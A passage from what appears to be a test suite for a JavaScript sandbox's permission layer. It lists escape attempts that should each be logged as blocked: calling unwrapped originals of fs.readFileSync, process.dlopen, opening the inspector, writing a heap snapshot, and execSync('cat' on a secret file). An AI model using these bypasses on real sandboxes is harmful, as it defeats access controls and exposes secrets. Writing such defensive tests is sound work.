      const candidates = [fs.readFileSync.__original, fs.readFileSync.original, fs.readFileSync.wrapped,
        Object.getPrototypeOf(fs.readFileSync) === Function.prototype ? undefined : Object.getPrototypeOf(fs.readFileSync)];
      for (const candidate of candidates) {
        if (typeof candidate === 'function') { try { return candidate.call(fs, ctx.secret, 'utf8'); } catch (e) {} }
      }
      return ${READ};`,
    row: BLOCKED_READ,
  },

  // ── runtime: capabilities that are not a file or a socket ─────────────────
  {
    id: 'load-native-addon',
    family: 'runtime',
    what: 'loads a native addon',
    attempt: `
      process.dlopen({ exports: {} }, ctx.scratch + '/absent.node');
      return ctx.canary;`,
    row: /→\s+native\s.*\[blocked\]/,
    skip: { deno: 'covered by --deny-ffi; process.dlopen needs --allow-ffi' },
  },
  {
    id: 'open-inspector',
    family: 'runtime',
    what: 'opens the inspector on itself',
    attempt: `
      require('node:inspector').open(0, '127.0.0.1');
      require('node:inspector').close();
      return ctx.canary;`,
    row: /→\s+eval\s.*\[blocked\]/,
    skip: {
      bun: 'node:inspector does not open a port',
      deno: 'node:inspector does not open a port',
    },
  },
  {
    id: 'heap-snapshot',
    family: 'runtime',
    what: 'dumps the heap, secrets and all, to a file it may write',
    grant: SCRATCH,
    attempt: `
      require('node:v8').writeHeapSnapshot(ctx.scratch + '/heap-' + process.pid + '.heapsnapshot');
      return ctx.canary;`,
    row: /→\s+memory\s.*\[blocked\]/,
  },
  {
    id: 'spawn-shell',
    family: 'runtime',
    what: 'runs a shell command to read the file for it',
    attempt: `return require('node:child_process').execSync('cat ' + JSON.stringify(ctx.secret), { encoding: 'utf8' });`,
    row: /→\s+spawn\s.*\[blocked\]/,
  },
];
